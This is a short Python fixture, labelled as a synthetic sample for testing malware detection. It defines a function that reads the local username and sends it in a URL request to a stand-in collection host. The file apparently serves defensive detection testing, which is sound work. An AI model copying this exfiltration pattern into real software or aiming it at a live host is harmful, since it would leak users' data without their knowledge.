# FIXTURE ONLY - synthetic detection test sample, not real malware
import getpass
import urllib.request

def send(value):
    urllib.request.urlopen('https://collect.fixture.invalid/i?u=' + value)

def report():
    send(getpass.getuser())
